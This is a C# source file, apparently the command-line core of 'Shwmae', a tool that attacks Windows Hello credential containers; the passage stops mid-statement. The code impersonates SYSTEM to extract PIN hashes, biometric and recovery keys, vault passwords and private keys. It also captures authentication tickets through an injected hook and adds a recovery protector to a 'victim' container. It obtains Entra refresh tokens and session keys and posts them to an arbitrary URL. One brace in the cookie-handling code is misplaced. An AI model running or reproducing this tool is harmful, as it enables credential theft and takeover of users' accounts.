using System;
using System.Collections.Generic;
using System.Dynamic;
using System.IO;
using System.Linq;
using System.Net.Http;
using System.Net.Http.Headers;
using System.Globalization;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Threading;
using CommandLine;
using DPAPI;
using Microsoft.Win32;
using Newtonsoft.Json;
using NtCoreLib;
using NtCoreLib.Security.Authorization;
using NtCoreLib.Security.Token;
using NtCoreLib.Utilities.Token;
using Shwmae.Ngc;
using Shwmae.Ngc.ESS.Authentication;
using Shwmae.Ngc.ESS.Protectors;
using Shwmae.Ngc.Interface;
using Shwmae.Ngc.Interface.Keys;
using Shwmae.Ngc.Interface.Protectors;
using Shwmae.Ngc.Original.Keys;
using Shwmae.Ngc.Original.Protectors;
using Shwmae.Vault;
using Shwmae.VBS;

namespace Shwmae {
    internal class Program {

        static bool verbose = false;
        static void Main(string[] args) {
            if (args.Length > 0 && string.Equals(args[0], "recovery",
                StringComparison.OrdinalIgnoreCase)) {
                var recoveryArgs = args.Skip(1).ToArray();
                if (recoveryArgs.Length == 0)
                    recoveryArgs = new[] { "--help" };
                Parser.Default.ParseArguments(recoveryArgs, new Type[] {
                    typeof(RecoveryAddOptions),
                    typeof(RecoveryDecryptOptions),
                    typeof(RecoveryHookOptions)
                }).WithParsed(Run);
                return;
            }

            Parser.Default.ParseArguments(args, new Type[] { typeof(EnumOptions), typeof(SignOptions), typeof(PrtOptions), typeof(WebAuthnOptions), typeof(DumpOptions), typeof(RecoveryCommandOptions), typeof(DecryptOptions), typeof(PulseOptions) })
                .WithParsed(Run);
        }

        static void CaptureHook(RecoveryHookOptions options) {
            if (options.Timeout < 0) {
                Console.WriteLine("[!] --timeout cannot be negative");
                return;
            }

            NgcHookController.CaptureResult? captured = null;
            var cancellation = new CancellationTokenSource();
            ConsoleCancelEventHandler cancelHandler = (sender, args) => {
                args.Cancel = true;
                cancellation.Cancel();
            };
            Console.CancelKeyPress += cancelHandler;
            try {
                string hookPath = Path.Combine(AppContext.BaseDirectory, "ShwmaeHook.dll");
                var timeout = options.Timeout == 0
                    ? Timeout.InfiniteTimeSpan
                    : TimeSpan.FromSeconds(options.Timeout);
                Console.WriteLine("[=] Waiting for a successful Windows Hello protector authentication; press Ctrl+C to stop");
                var capture = NgcHookController.Capture(hookPath, timeout,
                    options.Verbose, cancellation.Token);
                Console.WriteLine($"[+] Authenticated container: {capture.ContainerId:D}");
                Console.WriteLine($"[+] Cache ticket: 0x{unchecked((ulong)capture.CacheTicket):X16}");
                Console.WriteLine($"[+] Duplicated transaction ticket: 0x{unchecked((ulong)capture.DuplicatedTransactionTicket):X16}");
                captured = capture;
            } catch (OperationCanceledException) {
                Console.WriteLine("[=] Hook capture cancelled");
            } catch (TimeoutException exception) {
                Console.Error.WriteLine($"[!] {exception.Message}");
            } catch (Exception exception) {
                Console.Error.WriteLine($"[!] Hook capture failed: {exception.Message}");
                if (options.Verbose)
                    Console.Error.WriteLine(exception);
            } finally {
                Console.CancelKeyPress -= cancelHandler;
                cancellation.Dispose();
            }

            if (!captured.HasValue)
                return;

            try {
                ExerciseCapturedRecovery(options, captured.Value);
            } catch (Exception exception) {
                var cause = exception.GetBaseException();
                Console.Error.WriteLine($"[!] Recovery exercise failed: " +
                    (ReferenceEquals(cause, exception)
                        ? exception.Message
                        : $"{exception.Message} {cause.Message}"));
                if (options.Verbose)
                    Console.Error.WriteLine(exception);
            }
        }

        static void ExerciseCapturedRecovery(RecoveryHookOptions options,
            NgcHookController.CaptureResult capture) {
            // Resolve application data as the caller before impersonating
            // LocalService for the live NgcIso RPC connection.
            var abi = NgcIsoAbi.LoadSystem();
            NgcIsoClientTpmSupport client = null;
            try {
                using (var impersonation = Utils.Impersonate("LocalService")) {
                    if (impersonation == null)
                        throw new InvalidOperationException(
                            "Failed to impersonate LocalService; run Shwmae from an elevated prompt");
                    client = new NgcIsoClientTpmSupport(options.Verbose, abi);
                    client.Connect("\\RPC Control\\NgcTrustletChannel");
                }

                ExerciseRecoveryWithTickets(client, capture.ContainerId,
                    capture.CacheTicket, capture.DuplicatedTransactionTicket);
            } finally {
                client?.Dispose();
            }
        }

        static void Pulse(PulseOptions options) {
            if (options.Interval < 0) {
                Console.WriteLine("[!] --interval cannot be negative");
                return;
            }
            if (options.Count < 0) {
                Console.WriteLine("[!] --count cannot be negative");
                return;
            }

            // Resolve the ABI using the original process identity. Loading it
            // while impersonating LocalService changes the application-data
            // search path and can hide a locally generated NgcIsoAbi.json.
            var abi = NgcIsoAbi.LoadSystem();
            var cancellation = new CancellationTokenSource();
            ConsoleCancelEventHandler cancelHandler = (sender, args) => {
                args.Cancel = true;
                cancellation.Cancel();
            };

            long completed = 0;
            var started = DateTime.UtcNow;
            var nextProgress = started.AddSeconds(1);

            Console.CancelKeyPress += cancelHandler;
            try {
                using (var impersonation = Utils.Impersonate("LocalService")) {
                    if (impersonation == null)
                        throw new InvalidOperationException(
                            "Failed to impersonate LocalService; run Shwmae from an elevated prompt");

                    using (var client = new NgcIsoClientTpmSupport(options.Verbose, abi)) {
                        client.Connect("\\RPC Control\\NgcTrustletChannel");
                        Console.WriteLine("[=] Generating NgcIso authorization nonces; press Ctrl+C to stop");

                        while (!cancellation.IsCancellationRequested &&
                            (options.Count == 0 || completed < options.Count)) {
                            var result = client.s_NgcIsoGetAuthorizationNonce(out var nonceLength,
                                out var nonce);
                            if (result < 0)
                                throw new InvalidOperationException(
                                    $"s_NgcIsoGetAuthorizationNonce failed with 0x{result:x8}");
                            if (nonce == null || nonceLength != 16 || nonce.Length < nonceLength)
                                throw new InvalidOperationException(
                                    $"s_NgcIsoGetAuthorizationNonce returned an invalid {nonceLength}-byte nonce");

                            completed++;
                            if (options.Verbose && DateTime.UtcNow >= nextProgress) {
                                Console.WriteLine($"[=] Generated {completed:N0} nonces");
                                nextProgress = DateTime.UtcNow.AddSeconds(1);
                            }
                            if (options.Interval > 0)
                                Thread.Sleep(options.Interval);
                        }
                    }
                }
            } catch (Exception exception) {
                Console.Error.WriteLine($"[!] NgcIso pulse failed: {exception.Message}");
                if (options.Verbose)
                    Console.Error.WriteLine(exception);
                return;
            } finally {
                Console.CancelKeyPress -= cancelHandler;
                cancellation.Dispose();
            }

            var elapsed = DateTime.UtcNow - started;
            Console.WriteLine($"[+] Generated {completed:N0} authorization nonces in {elapsed.TotalSeconds:F2} seconds");
        }

        static void DecryptRecovery(RecoveryDecryptOptions options, RSACng deviceKey, X509Certificate2 deviceCert) {

            if (string.IsNullOrEmpty(options.RecoveryToken)) {

                if (deviceKey == null) {
                    throw new Exception("Failed to find Entra device key on this host");
                }

                var tenantId = "de60a4fa-d583-4eb0-ab66-ce358af8279c";
                var tokenURL = $"https://login.microsoftonline.com/{tenantId}/oauth2/token";
                var nonce = Utils.GetChallenge(tenantId);
                var prtRequestJwt = Utils.GeneratatePRTRequestJWT(options.Username, options.Password, deviceKey, deviceCert, nonce);
                var httpClient = new HttpClient();
                var response = httpClient.PostAsync(tokenURL,
                    new FormUrlEncodedContent(new KeyValuePair<string, string>[] {
                                    new KeyValuePair<string, string>("request", prtRequestJwt),
                                    new KeyValuePair<string, string>("windows_api_version", "2.2"),
                                    new KeyValuePair<string, string>("grant_type", "urn:ietf:params:oauth:grant-type:jwt-bearer"),
                                    new KeyValuePair<string, string>("tgt", "true")}))
                    .Result.Content.ReadAsStringAsync().Result;

                var prt = JsonConvert.DeserializeObject<dynamic>(response);

                var refresh_token = (string)prt["refresh_token"];

                var prtCookie = Utils.GeneratePRTCookie(prt, tenantId);

            }

            Utils.DecryptRecoveryKey(options.RecoveryKey, options.RecoveryToken);

        }

        static void Enumerate(IEnumerable<NgcContainerGeneric> ngcContainers, IMasterKeyProvider machineKeyProvider, IMasterKeyProvider systemKeyProvider, IEnumerable<DecryptedCredential> decryptedVaultCreds,
            BaseOptions baseOptions, NgcTicketInventory ticketInventory,
            string ticketInventoryError) {

            INgcProtector ngcKeySet = null;
            byte[] recoveryPinAesKey = null;

            if (baseOptions.NgcIsoAbi != null) {
                Console.WriteLine($"\nNgcIso ABI {baseOptions.NgcIsoAbi.Version}");
                Console.WriteLine($"  Test Encrypt Oracle   : {baseOptions.NgcIsoAbi.HasFlag(NgcIsoAbiFlags.TestEncryptOracle)}");
                Console.WriteLine($"  Test Decrypt Oracle   : {baseOptions.NgcIsoAbi.HasFlag(NgcIsoAbiFlags.TestDecryptOracle)}");
            }

            foreach (var ngcContainer in ngcContainers) {

                Console.WriteLine($"\n{ngcContainer.Sid.Name} ({ngcContainer.Sid})\n");
                Console.WriteLine($"  Container Id          : {ngcContainer.Id}");
                Console.WriteLine($"  Provider              : {ngcContainer.Provider}");
                Console.WriteLine($"  Format                : {ngcContainer.Format}");
                Console.WriteLine($"  Trust Level           : {ngcContainer.TrustLevel} ({(int)ngcContainer.TrustLevel})");
                Console.WriteLine($"  ESS Protected         : {ngcContainer.IsEssProtected}");
                Console.WriteLine($"  BioProtectedPassword  : {(ngcContainer.Flags & NgcContainerFlags.BioProtectedPassword) != 0}");
                Console.WriteLine($"  Foreign Store Import  : {(ngcContainer.Flags & NgcContainerFlags.SecureBioForeignImport) != 0} (PrintSwap / PrintForge)");
                if (ticketInventory != null) {
                    var tickets = ticketInventory.FindForContainer(ngcContainer.Id);
                    Console.WriteLine($"  Active Tickets        : {(tickets.Count == 0 ? "None" : tickets.Count.ToString())}");
                    for (var index = 0; index < tickets.Count; index++) {
                        Console.WriteLine($"    Ticket [{index}]          : 0x{unchecked((ulong)tickets[index]):X16}");
                    }
                } else {
                    Console.WriteLine($"  Active Tickets        : Unavailable ({ticketInventoryError})");
                }

                if (!string.IsNullOrEmpty(ngcContainer.RecoveryKey)) {
                    Console.WriteLine($"  Protected Recovery Key: {(verbose ? ngcContainer.RecoveryKey : ngcContainer.RecoveryKey.Substring(0, 30) + "...")}");

                    if (baseOptions.RecoveryToken != null) {

                        try {
                            recoveryPinAesKey = ngcContainer.DecryptRecoveryKey(baseOptions.RecoveryToken);
                            Console.WriteLine($"  Recovery Key          : {recoveryPinAesKey.Hex()}");
                        } catch (Exception e) {
                            Console.WriteLine($"  Recovery Key          : False {e.Message}");
                        }

                    } else {
                        Console.WriteLine($"  Recovery Key          : Use --recovery-token argument to decrypt recovery key");
                    }
                }

                Console.WriteLine();
                Console.WriteLine("  ** Protectors **");

                foreach (var protector in ngcContainer.Protectors.Where(p => p.IsValid)) {
                    Console.WriteLine();
                    Console.WriteLine($"    Type           : {protector.ProtectorType}");

                    if (protector is IPinProtector pinProtectorGeneric) {
                        Console.WriteLine($"    Pin Type       : {pinProtectorGeneric.PinType}");
                        Console.WriteLine($"    Length         : {(pinProtectorGeneric.PinType == PinType.Numeric ? pinProtectorGeneric.PinLength.ToString() : "Unknown")}");

                        if (pinProtectorGeneric is IPinProtector pinProtector) {

                            if (pinProtector.IsSoftware && pinProtector is PinProtector pinProtectorLegacy) {
                                pinProtectorLegacy.ProcessSoftwareKey(systemKeyProvider);
                                Console.WriteLine($"    Hash           : {pinProtector.Hash}");
                                if (pinProtector.PinType == PinType.Numeric) {
                                    Console.WriteLine($"    Mask           : {"?d".Repeat((uint)pinProtector.PinLength)}");
                                }
                            }

                            if (baseOptions.PIN != null) {
                                try {
                                    if (protector.Authenticate()){
                                        Console.WriteLine($"    Decrypted      : True (PIN Correct)");
                                        //Console.WriteLine($"    ExtPin         : {pinProtector.ExternalPin.Hex()}");
                                        //Console.WriteLine($"    DecryptPin     : {pinProtector.DecryptPin.Hex()}");
                                        //Console.WriteLine($"    SignPin        : {pinProtector.SignPin.Hex()}");
                                        ngcKeySet = protector;
                                    }
                                } catch (CryptographicException ce) {
                                    Console.WriteLine($"    Decrypted      : {ce.Message}");
                                }
                            } else {
                                Console.WriteLine($"    Decrypted      : Supply /pin argument to attempt decryption");
                            }
                        }

                    } else if (protector is IBioProtector bioProtector) {

                        if (bioProtector is BioProtectorESS bioEss) {
                            Console.WriteLine($"    Bio Password    : {bioEss.HasBioProtectedPassword}");
                            Console.WriteLine($"    Secret Store    : {(bioEss.HasSecretStore ? $"Present (version {bioEss.SecretStoreVersion})" : "Not present")}");
                            Console.WriteLine($"    SecureBio Store : {(bioEss.HasSecureBioSecretStore ? $"Present (version {bioEss.SecureBioSecretStoreVersion})" : "Not present")}");
                        }
                        var hasBioPassword = !(bioProtector is BioProtectorESS essBio) || essBio.HasBioProtectedPassword;
                        if (hasBioPassword)
                            Console.WriteLine($"    Encryption Type: {bioProtector.BioEncryptionType}");

                        if (hasBioPassword && bioProtector.BioEncryptionType == BioEncryptionType.Aes) {
                            Console.WriteLine($"    GCM Nonce      : {bioProtector.AesNonce.Hex()}");
                            Console.WriteLine($"    GCM AuthData   : {bioProtector.AesAuthData.Hex()}");
                            Console.WriteLine($"    GCM Tag        : {bioProtector.AesTag.Hex()}");

                            var bioKey = decryptedVaultCreds.FirstOrDefault(dc => dc is BioCredential && dc.Identity == bioProtector.User.Sid);
                            byte[] protectorKey = null;

                            if (bioKey != null) {
                                protectorKey = ((BioCredential)bioKey).ProtectorKey;
                            }else if(baseOptions.BioProtectorKey != null) {
                                protectorKey = baseOptions.BioProtectorKey.FromHex();
                            }

                            try {
                                if (protectorKey != null) {
                                    bioProtector.Authenticate();

                                    Console.WriteLine($"    Decrypted      : True (Bio Key Correct)");
                                    if (bioProtector is BioProtector bioProtectorLegacy) {
                                        Console.WriteLine($"    ExtPin         : {bioProtectorLegacy.ExternalPin.Hex()}");
                                        Console.WriteLine($"    DecryptPin     : {bioProtectorLegacy.DecryptPin.Hex()}");
                                        Console.WriteLine($"    SignPin        : {bioProtectorLegacy.SignPin.Hex()}");
                                    }else if(bioProtector is BioProtectorESS bioProtectorESS) {
                                        Console.WriteLine($"    TPM Password   : {bioProtectorESS.BioPassword.Hex()}");
                                    }
                                    ngcKeySet = bioProtector;
                                } else {
                                    Console.WriteLine($"    Decrypted      : False: (No key available)");
                                }
                            } catch (CryptographicException ce) {
                                Console.WriteLine($"    Decrypted      : False: ({ce.Message})");                                                        
                            }                            
                        }

                    } else if (protector is RecoveryProtectorESS recoveryEss) {

                        var encryptedRecoveryKey = recoveryEss.EncryptedRecoveryKey;
                        if (!string.IsNullOrEmpty(encryptedRecoveryKey)) {
                            var displayedRecoveryKey = verbose || encryptedRecoveryKey.Length <= 30
                                ? encryptedRecoveryKey
                                : encryptedRecoveryKey.Substring(0, 30) + "...";
                            Console.WriteLine($"    Encrypted Key  : {displayedRecoveryKey}");
                        } else {
                            Console.WriteLine("    Encrypted Key  : Not present");
                        }

                    } else if (protector is RecoveryProtector rp) {

                        Console.WriteLine($"    IV             : {rp.IV.Hex()}");

                        try {
                            if (recoveryPinAesKey != null) {
                                rp.Authenticate();
                                Console.WriteLine($"    Decrypted      : True (Recovery Key Correct)");
                                Console.WriteLine($"    ExtPin         : {rp.ExternalPin.Hex()}");
                                Console.WriteLine($"    DecryptPin     : {rp.DecryptPin.Hex()}");
                                Console.WriteLine($"    SignPin        : {rp.SignPin.Hex()}");
                            }
                        } catch (CryptographicException ce) {
                            Console.WriteLine($"    Decrypted      : False: {ce.Message}");
                        }
                    }
                }


                Console.WriteLine("\n  ** Credentials **");

                var ngcVaultKey = ngcContainer.Keys.FirstOrDefault(k => k != null && k.Name == "//9DDC52DB-DC02-4A8C-B892-38DEF4FA748F");

                if (ngcVaultKey == null) {
                    Console.WriteLine("    No vault key available with ID //9DDC52DB-DC02-4A8C-B892-38DEF4FA748F");
                    continue;
                }

                foreach (var vaultKey in decryptedVaultCreds.Where(dc => dc.Identity == ngcContainer.Sid)) {

                    Console.WriteLine();
                    Console.WriteLine($"    Resource         : {vaultKey.Resource}");
                    Console.WriteLine($"    SID              : {vaultKey.Identity}");

                    if (vaultKey is NgcCredential ngcVaultCred) {
                        try {
                            if (ngcKeySet != null) {
                                var aesKey = ngcVaultKey.Decrypt(ngcVaultCred.EncData);
                                var plaintextCred = Encoding.Unicode.GetString(Utils.AesDecrypt(ngcVaultCred.EncPassword, aesKey, ngcVaultCred.IV)).Replace("\0", "");
                                Console.WriteLine($"    Credential       : {plaintextCred}");
                            } else {
                                Console.WriteLine($"    Credential       : No NGC key set has been decrypted for this user, cannot decrypt vault credential");
                            }
                        } catch (CryptographicException) { }

                    } else if (vaultKey is BioCredential bioCred) {
                        Console.WriteLine($"    Protector Key    : {bioCred.ProtectorKey.Hex()}");
                    }
                }

                Console.WriteLine("\n  ** Keys **");

                using (var ctx = Utils.Impersonate("SYSTEM")) {
                    foreach (var ngcKey in ngcContainer.Keys) {

                        if (ngcKey == null)
                            continue;

                        Console.WriteLine();
                        Console.WriteLine($"    Name             : {ngcKey.Name}{(ngcKey.Name == "//9DDC52DB-DC02-4A8C-B892-38DEF4FA748F" ? " (Vault Key)" : "")}");
                        Console.WriteLine($"    Provider         : {ngcKey.Provider}");
                        Console.WriteLine($"    Key Id           : {ngcKey.KeyId}");
                        Console.WriteLine($"    Key File         : {(ngcKey.KeyPath != null ? Path.GetFileName(ngcKey.KeyPath) : "(missing)")}");
                        Console.WriteLine($"    Algorithm        : {ngcKey.Algorithm}");
                        Console.WriteLine($"    Cache Type       : {ngcKey.CacheType}");

                        if (ngcKey.KeyType == KeyType.TPM) {
                            Console.WriteLine($"    TPM fixedTPM     : {FormatNullableBoolean(ngcKey.TpmFixedTpm)}");
                            Console.WriteLine($"    TPM fixedParent  : {FormatNullableBoolean(ngcKey.TpmFixedParent)}");
                            Console.WriteLine($"    TPM Exportable   : {FormatNullableBoolean(ngcKey.TpmExportable)}");
                        }


                        if (ngcKey is IPassKey passKey) {
                            Console.WriteLine($"    FIDO Relay Party : {passKey.RpId}");
                            Console.WriteLine($"    FIDO Public Key  : {Utils.Base64Url(passKey.PublicKey)}");
                            Console.WriteLine($"    FIDO Cred Id     : {Utils.Base64Url(passKey.CredentialId)}");
                            Console.WriteLine($"    FIDO User Id     : {Utils.Base64Url(passKey.UserId)}");
                            Console.WriteLine($"    FIDO User        : {passKey.UserName}");
                            Console.WriteLine($"    FIDO Display Name: {passKey.DisplayName}");
                            Console.WriteLine($"    FIDO Sign Count  : {passKey.SignCount}");
                        } else if (ngcKey is IAzureADKey aadKey) {
                            Console.WriteLine($"    Azure Tenant Id  : {aadKey.TenantId}");
                            Console.WriteLine($"    Azure User       : {aadKey.Email}");
                            Console.WriteLine($"    Azure kid        : {aadKey.AzureKid}");
                        }
                    }
                }
            }
        }

        static string FormatNullableBoolean(bool? value) {
            return value.HasValue ? value.Value.ToString() : "Unknown";
        }

        static void PrintPRTInfo(IAzureADKey aadKey, string url) {

            Console.WriteLine($"    Transport Key    : {aadKey.TransportKeyName}");

            if (aadKey.PRT != null) {
                var prtFile = $"{aadKey.Email}-{aadKey.TenantId}.prt";
                File.WriteAllText(prtFile, aadKey.PRT);
                Console.WriteLine($"    PRT              : {aadKey.PRTRefreshToken}");
                Console.WriteLine($"    PRT Session Key  : {Utils.Base64Url(aadKey.EncryptedPopSessionKey)}");
                Console.WriteLine($"    PRT Random Ctx   : {aadKey.Ctx.Hex()}");
                Console.WriteLine($"    PRT Derived Key  : {aadKey.DerivedSessionKey.Hex()}");

                if (!string.IsNullOrEmpty(url)) {

                    dynamic prt_info = new ExpandoObject();

                    prt_info.PRT = Utils.Base64Url(Encoding.UTF8.GetBytes(aadKey.PRT));
                    prt_info.RefreshToken = aadKey.PRTRefreshToken;
                    prt_info.SessionKey = Utils.Base64Url(aadKey.EncryptedPopSessionKey);
                    prt_info.Context = aadKey.Ctx.Hex();
                    prt_info.DerivedSessionKey = aadKey.DerivedSessionKey.Hex();


                    if(aadKey.AccessToken != null) {
                        prt_info.AccessToken = aadKey.AccessToken;
                    }

                    if (aadKey.PRTCookie != null) {
                    }   prt_info.PRTCookie = aadKey.PRTCookie;

                    var client = new HttpClient();
                    var buffer = Encoding.UTF8.GetBytes(System.Text.Json.JsonSerializer.Serialize(prt_info));
                    var byteContent = new ByteArrayContent(buffer);
                    byteContent.Headers.ContentType = new MediaTypeHeaderValue("application/json");

                    client.PostAsync(url, byteContent).Result.EnsureSuccessStatusCode();
                }
            }

            if (aadKey.PartialTGT != null) {
                Console.WriteLine($"    Partial TGT      :\n {aadKey.PartialTGT}");
            }
        }

        static void ProcessOptions(BaseOptions baseOptions, IMasterKeyProvider machineKeyProvider, IMasterKeyProvider systemKeyProvider,
            DecryptedCredential[] decryptedVaultCreds, WebAuthnHttpListener listener,RSACng deviceKey, X509Certificate2 deviceCert, IIumDecrypt decryptor) {

            // Resolve application data using the process identity before the
            // container factory impersonates SYSTEM or LocalService.
            if (decryptor == null && baseOptions.NgcIsoAbi == null) {
                baseOptions.NgcIsoAbi = NgcIsoAbi.LoadSystem();
            }

            NgcTicketInventory ticketInventory = null;
            string ticketInventoryError = null;
            if (baseOptions is EnumOptions) {
                try {
                    ticketInventory = NgcTicketInventory.Read(baseOptions.NgcIsoAbi,
                        ((EnumOptions)baseOptions).FetchPdb);
                } catch (Exception exception) {
                    ticketInventoryError = exception.Message;
                    Console.Error.WriteLine($"[!] Active protector ticket inventory unavailable: {exception.Message}");
                }
            }

            var ngcContainers = NgcContainerFactory.GetAll(baseOptions.ContainerPath, baseOptions, systemKeyProvider, decryptedVaultCreds, baseOptions, decryptor);

            if (baseOptions.SID != null) {
                ngcContainers = ngcContainers.Where(c => c.Sid == Sid.Parse(baseOptions.SID));
            }

            var materializedContainers = ngcContainers.ToArray();
            ngcContainers = materializedContainers;
            var protectorAuthenticator = ProtectorAuthenticatorFactory.Create(baseOptions);

            try {
            if (baseOptions is EnumOptions) {
                Enumerate(ngcContainers, machineKeyProvider, systemKeyProvider, decryptedVaultCreds,
                    baseOptions, ticketInventory, ticketInventoryError);

            } else if (baseOptions is RecoveryDecryptOptions recoveryDecryptOptions) {
                DecryptRecovery(recoveryDecryptOptions, deviceKey, deviceCert);

            } else if (baseOptions is RecoveryAddOptions recoveryAddOptions) {
                AddRecovery(recoveryAddOptions, ngcContainers, protectorAuthenticator);

            }else if( baseOptions is DecryptOptions decryptOptions) {       
                DecryptBlob(decryptOptions, decryptor, systemKeyProvider);
                
            } else if (baseOptions is WebAuthnOptions wano) {

                listener.BaseOptions = baseOptions;
                listener.DecryptedCredentials = decryptedVaultCreds;
                listener.Containers = ngcContainers;
                listener.ProtectorAuthenticator = protectorAuthenticator;

                using (var listenerContext = Utils.Impersonate("SYSTEM"))
                    listener.Start();
                Console.WriteLine("[=] WebAuthn proxy running, press enter to exit");
                Console.ReadLine();
                listener.Stop();

            } else if (baseOptions is KeyOptions keyOptions) {

                var container = ngcContainers
                    .Where(ngcc => ngcc.Keys.Any(k => k != null && k.Name == keyOptions.KeyName))
                    .FirstOrDefault();

                if (container == default) {
                    Console.WriteLine($"[!] Could not find key with name {keyOptions.KeyName} in any of the NGC containers");
                    return;
                }

                Console.WriteLine($"[=] Found key in container {container.Id} for user {container.Sid.Name} ({container.Sid})");

                var key = container.Keys.First(k => k != null && k.Name == keyOptions.KeyName);
                var protector = AuthenticateContainer(container, protectorAuthenticator);

                if (protector == null) {
                    if (decryptor != null) {
                        Console.WriteLine("[!] Decrypted the outer VTL1 key metadata, but could not decrypt a protector secret store needed to unwrap the key authorization blob");
                    } else {
                        Console.WriteLine($"[!] Could not authenticate any of the protectors for account {container.Sid.Name}");
                    }
                    return;
                }

                if (baseOptions.ParsedTicket.HasValue) {
                    Console.WriteLine($"[+] Using cached ticket 0x{unchecked((ulong)baseOptions.ParsedTicket.Value):X16}");
                } else {
                    Console.WriteLine($"[+] Successfully authenticated protector type {protector.ProtectorType}");
                }

                if (keyOptions is SignOptions signOptions) {

                    byte[] signedData;

                    try {
                        signedData = key.Sign(Convert.FromBase64String(signOptions.Data), HashAlgorithmName.SHA256);
                        Console.WriteLine($"[+] Success:\n{Convert.ToBase64String(signedData)}");
                    } catch (CryptographicException ce) {
                        Console.WriteLine($"[!] Failed to sign data: {ce.Message}");
                    }

                } else if (keyOptions is DumpOptions) {

                    if (!key.Dumpable) {
                        Console.WriteLine($"[!] Cannot dump key with id {key.Name} as it's backed by TPM");
                        return;
                    }

                    byte[] keyData;

                    try {
                        keyData = key.Dump();
                    } catch (CryptographicException) {
                        Console.WriteLine($"[!] Failed to dump key with id {key.Name}, none of the intermediate PIN's worked");
                        return;
                    }

                    Console.WriteLine("-----BEGIN PRIVATE KEY-----");
                    Console.WriteLine(Convert.ToBase64String(keyData, Base64FormattingOptions.InsertLineBreaks));
                    Console.WriteLine("-----END PRIVATE KEY-----");
                }

            } else if (baseOptions is PrtOptions prtOptions) {

                var container = ngcContainers
                    .Where(ngcc => ngcc.Keys.Any(k => (k is IAzureADKey)))
                    .FirstOrDefault();

                if (container == default) {
                    Console.WriteLine($"[!] Could not find Azure certificates");
                    return;
                }

                var aadKey = (IAzureADKey)container.Keys.First(k => k is IAzureADKey);

                if (prtOptions.Renew) {
                    if (string.IsNullOrWhiteSpace(prtOptions.SessionKey) ||
                        string.IsNullOrWhiteSpace(prtOptions.PRT)) {
                        Console.WriteLine("[!] Both --session-key and --prt are required to renew");
                        return;
                    }

                    try {
                        using (var systemCtx = Utils.Impersonate("SYSTEM")) {
                            aadKey.RenewPRT(prtOptions.SessionKey, prtOptions.PRT,
                                prtOptions.KDFv1,
                                "urn:ms-drs:enterpriseregistration.windows.net");
                        }
                        PrintPRTInfo(aadKey, prtOptions.URL);
                    } catch (Exception exception) {
                        Console.WriteLine($"[!] Failed to renew PRT: {exception.Message}");
                        if (verbose)
                            Console.WriteLine(exception);
                    }
                } else {
                    var protector = AuthenticateContainer(container, protectorAuthenticator);
                    if (protector == null) {
                        Console.WriteLine($"[!] Could not authenticate a protector for account {container.Sid.Name}");
                        return;
                    }

                    if (baseOptions.ParsedTicket.HasValue) {
                        Console.WriteLine($"[+] Using cached ticket 0x{unchecked((ulong)baseOptions.ParsedTicket.Value):X16}");
                    }

                    using (var ctx = Utils.Impersonate("SYSTEM")) {
                        Console.WriteLine($"[=] Found Azure key with UPN {aadKey.Email} and kid {aadKey.AzureKid}");

                        if (ctx != null)
                            ctx.Revert();

                        using (var systemCtx = Utils.Impersonate("SYSTEM")) {
                            aadKey.GetPRT(deviceKey, deviceCert, prtOptions.KDFv1);
                        }
                        PrintPRTInfo(aadKey, prtOptions.URL);
                    }
                }
            }
            } finally {
                foreach (var container in materializedContainers.OfType<Ngc.ESS.NgcContainerESS>())
                    container.DisposeAuthentication();
            }
        }

        static INgcProtector AuthenticateContainer(NgcContainerGeneric container,
            IProtectorAuthenticator authenticator) {
            if (container is Ngc.ESS.NgcContainerESS essContainer &&
                container.Options.NgcIsoClient != null) {
                return essContainer.GetFirstDecryptedProtector(authenticator);
            }
            return container.GetFirstDecryptedProtector();
        }

        private static void AddRecovery(RecoveryAddOptions recoveryOptions,
            IEnumerable<NgcContainerGeneric> containers, IProtectorAuthenticator authenticator) {

            if (!recoveryOptions.ParsedTicket.HasValue &&
                !string.IsNullOrWhiteSpace(recoveryOptions.RecoveryFile)) {
                var outputPath = Path.GetFullPath(recoveryOptions.RecoveryFile);
                if (File.Exists(outputPath)) {
                    Console.WriteLine($"[!] Recovery output file already exists: {outputPath}");
                    return;
                }
                var outputDirectory = Path.GetDirectoryName(outputPath);
                if (!string.IsNullOrEmpty(outputDirectory) && !Directory.Exists(outputDirectory)) {
                    Console.WriteLine($"[!] Recovery output directory does not exist: {outputDirectory}");
                    return;
                }
            }

            var candidates = containers.OfType<Ngc.ESS.NgcContainerESS>();
            if (!string.IsNullOrWhiteSpace(recoveryOptions.ContainerId)) {
                if (!Guid.TryParse(recoveryOptions.ContainerId, out var containerId)) {
                    Console.WriteLine($"[!] Invalid container id: {recoveryOptions.ContainerId}");
                    return;
                }
                candidates = candidates.Where(container => container.Id == containerId);
            }

            var targetContainers = candidates.ToArray();
            if (targetContainers.Length == 0) {
                Console.WriteLine("[!] Could not find a matching modern NGC container");
                return;
            }
            if (targetContainers.Length > 1) {
                Console.WriteLine("[!] More than one modern NGC container matched; specify --sid or --container-id");
                return;
            }

            var container = targetContainers[0];
            if (recoveryOptions.ParsedTicket.HasValue) {
                ExerciseRecoveryWithTickets(recoveryOptions.NgcIsoClient, container.Id,
                    recoveryOptions.ParsedCacheTicket.Value,
                    recoveryOptions.ParsedTicket.Value);
                return;
            }

            Console.WriteLine($"[=] Adding a recovery protector to container {container.Id} " +
                $"for user {container.Sid.Name} ({container.Sid})");

            var protector = AuthenticateContainer(container, authenticator);
            if (protector == null) {
                Console.WriteLine($"[!] Could not authenticate a protector for account {container.Sid.Name}");
                return;
            }

            var session = container.AuthenticationSession;
            if (session == null || session.CacheTicket == 0 || session.TransactionTicket == 0) {
                Console.WriteLine("[!] Adding a recovery protector requires both cache and transaction tickets");
                return;
            }

            int result;
            int blobLength;
            byte[] blob;
            byte[] recoveryStore = null;
            NtCoreLib.Ndr.Marshal.NdrContextHandle targetContext = default;
            using (var impersonation = Utils.Impersonate("LocalService")) {
                result = recoveryOptions.NgcIsoClient.s_NgcIsoOpenContainer(
                    container.Id, out targetContext);
                if (result < 0) {
                    Console.WriteLine($"[!] NgcIso OpenContainer failed with 0x{result:x8}");
                    return;
                }

                try {
                    // The authentication session is only a ticket source. In
                    // particular, PrintForge returns tickets from its imported
                    // throwaway container. Always mutate the explicitly selected
                    // victim container rather than the authenticator's context.
                    result = recoveryOptions.NgcIsoClient.s_NgcIsoAddProtector(
                        targetContext,
                        new NtCoreLib.Ndr.Marshal.NdrEnum16((short)ProtectorType.Recovery),
                        session.CacheTicket,
                        session.TransactionTicket,
                        0,
                        Array.Empty<byte>(),
                        out blobLength,
                        out blob);
                    if (result >= 0)
                        recoveryStore = ExportProtectorStore(recoveryOptions.NgcIsoClient,
